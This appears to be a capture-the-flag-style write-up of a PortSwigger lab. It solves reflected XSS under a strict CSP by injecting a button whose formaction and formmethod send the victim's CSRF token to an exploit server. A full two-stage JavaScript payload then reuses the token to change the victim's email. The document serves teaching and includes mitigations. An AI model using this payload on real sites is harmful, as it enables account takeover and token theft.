# Lab 15: Reflected XSS Protected by Very Strict CSP, with Dangling Markup Attack

**Difficulty:** Practitioner  
**Status:** Solved  
**Platform:** PortSwigger Web Security Academy  
**Vulnerability:** Reflected Cross-Site Scripting (XSS)  
**Additional Technique:** Dangling Markup Injection and Form Hijacking  
**Impact:** CSRF Token Exfiltration and Account Modification

---

## 1. Lab Overview

This lab demonstrates how a reflected XSS vulnerability can be exploited even when an application implements a very restrictive Content Security Policy (CSP).

The application contains a vulnerable email parameter on the account page. Although the CSP prevents the browser from loading external subresources, the reflected input can still be used to inject HTML markup into the page.

The objective was to:

1. Inject a clickable button into the victim's account page.
2. Use the button to hijack the existing email-change form.
3. Submit the form to the attacker-controlled exploit server.
4. Capture the victim's CSRF token from the request.
5. Use the captured token to submit an email-change request.
6. Change the victim's email address to `hacker@evil-user.net`.

The important part of this lab was understanding that **CSP restrictions do not automatically prevent every form of HTML injection or form hijacking**.

## 2. Understanding the Application

Before constructing the exploit, I examined the account page and inspected its HTML structure.

The account page contains an email-change form.

The relevant structure was:

```html
<form class="login-form"
      name="change-email-form"
      action="/my-account/change-email"
      method="POST">

    <label>Email</label>

    <input required
           type="email"
           name="email"
           value="">

    <input required
           type="hidden"
           name="csrf"
           value="VICTIM_CSRF_TOKEN">

    <button class="button" type="submit">
        Update email
    </button>
</form>
```

Two elements were particularly important:

- The `email` input contains the value that will be submitted when the form is submitted.
- The hidden `csrf` input contains the token required to authorize the email-change request.

The CSRF token is not visible in the normal page interface, but it is present in the HTML and can be inspected through browser developer tools.

### Screenshot 1 — Account Page

![Account page showing the email-change form](images/01-account-page.png)

### Screenshot 2 — Inspecting the Form and CSRF Input

![Developer tools showing the email-change form and hidden CSRF input](images/02-account-form-csrf.png)

**Important observation:** The CSRF token shown in my initial browser inspection belonged to my own authenticated session. It was not the simulated victim's token. The exploit needed to retrieve the token from the victim's browser when the victim visited the injected page.

## 3. Understanding the CSP Restriction

The lab uses a restrictive Content Security Policy.

The response contained the following policy:

```http
Content-Security-Policy: default-src 'self'; object-src 'none'; style-src 'self'; script-src 'self'; img-src 'self'; base-uri 'none'
```

Breaking down the relevant directives:

| Directive | Meaning |
|---|---|
| `default-src 'self'` | By default, resources can only be loaded from the application's own origin. |
| `object-src 'none'` | Prevents loading plugin-based resources such as objects and embeds. |
| `style-src 'self'` | Restricts stylesheets to the application's own origin. |
| `script-src 'self'` | Restricts JavaScript resources to the application's own origin. |
| `img-src 'self'` | Restricts image resources to the application's own origin. |
| `base-uri 'none'` | Prevents the document from using a base URL. |

The important restriction was that external scripts and images could not simply be loaded from the exploit server.

This meant that a conventional approach involving an external JavaScript file or image-based exfiltration would not work under the policy.

Instead of trying to load an external resource, I focused on the existing HTML form and how its submission destination could be changed.

## 4. Identifying the Reflected Injection Point

The account page accepted an `email` parameter.

I used this parameter as the injection point:

```text
/my-account?email=...
```

The application reflected the supplied value into the account page.

The important observation was that the reflected value could be used to introduce HTML markup rather than being treated exclusively as ordinary email text.

I used the following structure:

```html
blah@blah"><button
    class="button"
    formaction="EXPLOIT_SERVER"
    formmethod="get"
    type="submit">
    Click me
</button>
```

The payload performs several operations:

1. `blah@blah` provides an initial email-like value.
2. `">` attempts to terminate the existing quoted attribute and introduce new markup.
3. `<button>` creates a new button.
4. `formaction` overrides the destination of the form submission.
5. `formmethod="get"` changes the submission method to GET.
6. `type="submit"` makes the button submit the surrounding form.
7. `Click me` provides the visible text required by the lab.

The crucial detail is that the injected button is placed inside the existing email-change form.

This allows the button to reuse the form's existing inputs, including the hidden CSRF token.

### Screenshot 3 — Injected Button in the Account Page

![Account page showing the injected Click me button](images/03-injected-button.png)

## 5. Understanding Form Hijacking

This was the central technique used in the lab.

HTML forms support attributes that allow individual submit buttons to override the form's normal submission configuration.

Two attributes were particularly useful:

| Attribute | Purpose |
|---|---|
| `formaction` | Overrides the URL to which the form is submitted. |
| `formmethod` | Overrides the HTTP method used for the form submission. |

The original form submitted data to:

```text
/my-account/change-email
```

using:

```text
POST
```

However, the injected button changed these values:

```html
formaction="https://EXPLOIT-SERVER/exploit"
formmethod="get"
```

When the victim clicks the injected button, the browser submits the existing form fields to the exploit server using GET.

This includes the hidden CSRF input.

Conceptually, the resulting request looks like:

```http
GET /exploit?email=...&csrf=VICTIM_CSRF_TOKEN HTTP/1.1
Host: exploit-server.net
```

The important point is that the browser submits the form's existing controls. The injected button does not need to read the hidden token using JavaScript.

This is why form hijacking was useful in this scenario.

## 6. Exploit Server: Two-Stage Payload

I implemented the exploit server code using two branches.

The first branch handles the initial victim visit. The second branch executes after the CSRF token has been received.

### Complete Exploit Server Payload

```html
<body>
<script>
const academyFrontend = "https://0a9f00ed038b06ba801803e1004100b4.web-security-academy.net/";
const exploitServer = "https://exploit-0a03002803c0062d800a024901ec002f.exploit-server.net/exploit";

const url = new URL(location);
const csrf = url.searchParams.get('csrf');

if (csrf) {
    const form = document.createElement('form');
    const email = document.createElement('input');
    const token = document.createElement('input');

    token.name = 'csrf';
    token.value = csrf;

    email.name = 'email';
    email.value = 'hacker@evil-user.net';

    form.method = 'post';
    form.action = `${academyFrontend}my-account/change-email`;

    form.append(email);
    form.append(token);

    document.documentElement.append(form);
    form.submit();

} else {
    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
</script>
</body>
```

### Screenshot 4 — Exploit Server Payload

![Exploit server containing the two-stage JavaScript payload](images/04-exploit-server-payload.png)

## 7. Stage 1 — Injecting the Button into the Victim's Account Page

The first branch is executed when the exploit server is opened without a `csrf` parameter.

```javascript
} else {
    location = `${academyFrontend}my-account?email=blah@blah%22%3E%3Cbutton+class=button%20formaction=${exploitServer}%20formmethod=get%20type=submit%3EClick%20me%3C/button%3E`;
}
```

This redirects the browser to the vulnerable account page.

The URL contains the injected HTML, URL-encoded so that it can be passed through the query parameter.

The relevant decoded portion is:

```html
blah@blah"><button class=button
    formaction=EXPLOIT_SERVER
    formmethod=get
    type=submit>
    Click me
</button>
```

When the victim visits the page, the application reflects the input and the injected button becomes part of the page's HTML.

The victim sees a button labelled:

```text
Click me
```

When clicked, it submits the existing email-change form to the exploit server instead of the application's original endpoint.

### Screenshot 5 — Victim Page Showing the Injected Button

![Victim account page displaying the injected button](images/05-victim-injected-button.png)

## 8. Stage 2 — Capturing the CSRF Token

After the victim clicks the injected button, the browser submits the existing form to the exploit server using GET.

The form contains the hidden CSRF input, so its value is included in the request URL.

The exploit server receives a request containing the token.

The following code extracts it:

```javascript
const url = new URL(location);
const csrf = url.searchParams.get('csrf');
```

Here:

- `location` represents the current exploit-server URL.
- `new URL(location)` creates a URL object.
- `searchParams.get('csrf')` retrieves the value of the `csrf` query parameter.

The token is now available to the exploit server's JavaScript.

### Screenshot 6 — CSRF Token Reaching the Exploit Server

![Exploit server URL showing the submitted form parameters](images/06-exploit-server-captured-token.png)

**Important:** The captured token belongs to the victim's authenticated session because the form submission originated from the victim's browser.

## 9. Stage 3 — Using the Captured Token to Change the Email

Once the token is available, the first branch executes:

```javascript
if (csrf) {
```

The exploit creates a new HTML form:

```javascript
const form = document.createElement('form');
const email = document.createElement('input');
const token = document.createElement('input');
```

It then configures the two required inputs.

### CSRF Token

```javascript
token.name = 'csrf';
token.value = csrf;
```

This places the captured victim CSRF token into the new form.

### Target Email Address

```javascript
email.name = 'email';
email.value = 'hacker@evil-user.net';
```

This sets the email address that will be submitted.

### Configure the Form

```javascript
form.method = 'post';
form.action = `${academyFrontend}my-account/change-email`;
```

The form is configured to send a POST request to the application's email-change endpoint.

### Append and Submit

```javascript
form.append(email);
form.append(token);

document.documentElement.append(form);
form.submit();
```

The inputs are added to the form, the form is attached to the document, and the browser submits it.

The resulting request is conceptually:

```http
POST /my-account/change-email HTTP/1.1
Host: web-security-academy.net
Content-Type: application/x-www-form-urlencoded

email=hacker@evil-user.net&csrf=VICTIM_CSRF_TOKEN
```

The application receives the request with the victim's CSRF token and processes the email-change operation.

### Screenshot 7 — Email-Change Request and Form

![Developer tools showing the email-change form and CSRF input](images/07-email-change-form.png)

## 10. Understanding Why the Attack Works

The attack succeeds because it combines multiple browser and application behaviors.

| Technique | Role in the Attack |
|---|---|
| Reflected XSS | Allows attacker-controlled HTML to appear in the account page. |
| HTML injection | Creates the additional submit button. |
| Form hijacking | Changes where the existing form submits its data. |
| GET submission | Places the form fields in the exploit-server request URL. |
| CSRF token capture | Retrieves the victim's token from the submitted form data. |
| Cross-origin form submission | Allows the exploit page to submit a form to the application. |
| CSRF token reuse | Authorizes the email-change request using the captured token. |

### Why the Strict CSP Did Not Stop the Attack

The CSP restricted resource loading and script execution from external origins. However, the attack did not rely on loading an external JavaScript file into the vulnerable application.

Instead, it used reflected HTML injection to create a submit button and changed the destination of an existing form.

The exploit-server page then handled the captured token and submitted a separate form.

The distinction is important: **a restrictive CSP can reduce the impact of XSS, but it does not automatically eliminate HTML injection, form hijacking, or every possible data-exfiltration technique.**

## 11. Root Cause

The underlying issue was the unsafe reflection of user-controlled input into the account page.

The application did not correctly encode the reflected email parameter for its HTML attribute context.

This allowed an attacker to introduce additional HTML elements and manipulate the existing form.

The application also exposed a CSRF token in a hidden form field. Hidden inputs are not secret from the browser or from scripts and markup that can access or submit the form.

The CSRF token was intended to protect the email-change operation, but the attacker could obtain it through the form-hijacking technique.

## 12. Security Lessons and Mitigation

This lab demonstrates why applications must defend against both XSS and CSRF-related abuse.

Recommended mitigations:

1. **Context-aware output encoding:** Encode user-controlled data correctly before inserting it into HTML attributes or other contexts.
2. **Avoid unsafe HTML insertion:** Do not construct page markup by directly concatenating untrusted input.
3. **Strengthen CSP:** Use a carefully designed CSP, including appropriate restrictions on script execution and form destinations.
4. **Use CSP `form-action`:** Restrict the destinations to which forms can submit.
5. **Protect state-changing operations:** Require valid CSRF tokens and validate them on the server.
6. **Use SameSite cookies:** Configure session cookies with an appropriate `SameSite` policy as an additional CSRF defense.
7. **Avoid relying on hidden fields for secrecy:** Hidden form inputs are accessible to the browser and should never be treated as confidential.

A key distinction: CSRF tokens help prevent unauthorized cross-site requests, but they do not protect an application from an XSS vulnerability that allows an attacker to obtain those tokens.

## 13. Key Takeaways

The most important lesson from this lab was understanding that a strict CSP does not necessarily make an application immune to XSS-related attacks.

I initially needed to understand how to work around the restriction on external resources. The key realization was that I did not need to load an external script or image to retrieve the CSRF token.

Instead, I could:

1. Inject a button through the reflected email parameter.
2. Place that button inside the existing email-change form.
3. Override the form's submission destination using `formaction`.
4. Change the submission method using `formmethod="get"`.
5. Capture the victim's CSRF token from the exploit-server request.
6. Create a new POST form containing the captured token.
7. Submit the email-change request to the application.

This lab reinforced the importance of understanding browser form behavior, HTML parsing, CSP restrictions, CSRF protection, and how multiple seemingly separate weaknesses can be combined into one attack.

**Final takeaway:** A restrictive CSP is an important defense-in-depth mechanism, but preventing XSS requires correct output encoding and safe handling of untrusted input. An attacker may still abuse HTML injection and browser form behavior to compromise sensitive operations.

---

## References

- [PortSwigger — Cross-site scripting (XSS)](https://portswigger.net/web-security/cross-site-scripting)
- [PortSwigger — Content Security Policy (CSP)](https://portswigger.net/web-security/cross-site-scripting/content-security-policy)
- [PortSwigger — Cross-site request forgery (CSRF)](https://portswigger.net/web-security/csrf)
- [MDN — HTML `<button>` element](https://developer.mozilla.org/en-US/docs/Web/HTML/Element/button)
- [MDN — Content Security Policy](https://developer.mozilla.org/en-US/docs/Web/HTTP/Guides/CSP)
